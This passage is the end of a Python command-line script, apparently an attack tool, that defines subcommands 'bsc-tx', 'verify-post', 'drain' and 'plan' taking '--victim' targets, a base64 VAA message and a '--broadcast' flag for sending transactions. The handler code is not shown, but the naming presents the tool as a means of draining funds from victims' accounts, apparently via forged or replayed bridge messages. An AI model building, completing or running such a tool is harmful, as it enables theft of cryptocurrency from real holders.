    p = sub.add_parser("bsc-tx"); p.add_argument("--victim", required=True); p.add_argument("--broadcast", action="store_true"); p.set_defaults(func=cmd_bsc_tx)
    p = sub.add_parser("verify-post"); p.add_argument("--victim", required=True); p.add_argument("--vaa-b64"); p.add_argument("--broadcast", action="store_true"); p.set_defaults(func=cmd_verify_post)
    p = sub.add_parser("drain"); p.add_argument("--victim", required=True); p.add_argument("--vaa-b64"); p.add_argument("--broadcast", action="store_true"); p.add_argument("--simulate", action="store_true"); p.set_defaults(func=cmd_drain)
    p = sub.add_parser("plan"); p.add_argument("--victims", required=True); p.set_defaults(func=cmd_plan)
    args = ap.parse_args()
    args.func(args)

if __name__ == "__main__":
    main()
